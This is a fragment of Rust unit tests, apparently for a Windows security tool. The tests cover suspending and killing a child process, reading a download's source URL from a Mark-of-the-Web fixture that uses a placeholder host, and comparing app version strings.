    let mut child = std::process::Command::new("ping").args(["-n", "30", "127.0.0.1"]).stdout(std::process::Stdio::null()).spawn().unwrap();
    assert!(crate::sys::suspend(child.id(), true));
    assert!(crate::sys::suspend(child.id(), false));
    assert!(crate::sys::kill(child.id()));
    let _ = child.wait();
}

#[test]
fn download_address_from_mark_of_the_web() {
    let d = std::env::temp_dir().join("spiny-motw");
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("a.exe");
    std::fs::write(&f, b"x").unwrap();
    std::fs::write(format!("{}:Zone.Identifier", f.display()), "[ZoneTransfer]\nZoneId=3\nHostUrl=https://Evil.example/Payload.exe/\n").unwrap();
    let url = crate::sys::download_url(&f).unwrap();
    assert_eq!(crate::engine::normal_url(&url), "evil.example/payload.exe");
    assert_eq!(crate::engine::normal_url("http://evil.example/payload.exe"), "evil.example/payload.exe");
}

#[test]
fn app_version_compare() {
    assert!(crate::update::newer("v0.6.0", "0.5.0"));
    assert!(crate::update::newer("v0.10.0", "0.9.9"));
    assert!(!crate::update::newer("v0.5.0", "0.5.0"));
    assert!(!crate::update::newer("v0.4.9", "0.5.0"));
}
